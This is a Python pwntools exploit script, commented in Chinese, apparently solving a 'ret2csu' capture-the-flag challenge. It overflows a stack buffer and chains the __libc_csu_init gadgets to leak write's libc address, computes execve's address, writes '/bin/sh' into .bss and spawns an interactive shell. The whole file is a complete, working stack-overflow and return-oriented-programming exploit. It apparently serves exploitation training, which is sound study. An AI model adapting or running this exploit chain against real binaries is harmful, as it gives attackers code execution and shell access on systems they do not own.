from pwn import *
context.log_level = 'error' 

level5 = ELF('./ret2csu')
sh = process('./ret2csu')

#用过函数名获取地址
write_got = level5.got['write']
read_got = level5.got['read']
main_addr = level5.symbols['main']
#关键地址，通过objdump/readelf查询
bss_base = 0x601038              
csu_front_addr = 0x400600
csu_end_addr = 0x40061A
#占位用
fakeebp = b'b' * 8                 

#csu调用,rbx=0,rbp=1可跳过循环，开始执行csu尾部pop序列
def csu(rbx, rbp, r12, r13, r14, r15, last):
    #填充缓冲区128字节+覆盖saved rbp
    payload = b'a' * 0x80 + fakeebp  
    #跳到csu尾部，腾出6个字节，按需填充6个字节
    payload += p64(csu_end_addr) + p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)  
    payload += p64(csu_front_addr)
    payload += b'a' * 0x38
    #最后回到的地址，一般是程序入口
    payload += p64(last) 
    sh.send(payload)
    sleep(1)

#调用write(1, write_got, 8)，泄露 write 的真实地址
sh.recvuntil(b'Hello, World\n')
#调用write_got指向的write函数，输出write的真实地址，泄露后返回main重新执行
csu(0, 1, write_got, 8, write_got, 1, main_addr)

#接收8字节的write真实地址
write_addr = u64(sh.recv(8))         
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
#计算libc基址
libc_base = write_addr - libc.symbols['write']
#计算execve地址
execve_addr = libc_base + libc.symbols['execve'] 
log.success('execve_addr ' + hex(execve_addr))

#调用 read(0, bss_base, 16)，把execve地址和/bin/sh写入BSS附近的可写地址
sh.recvuntil(b'Hello, World\n')
#调用read读入16字节到bss_base
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
#写入8字节execve地址和8字节/bin/sh字符串
sh.send(p64(execve_addr) + b'/bin/sh\x00')  

#调用execve("/bin/sh", 0, 0)
sh.recvuntil(b'Hello, World\n')
#实际调用execve("/bin/sh", NULL, NULL)
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)
sh.interactive()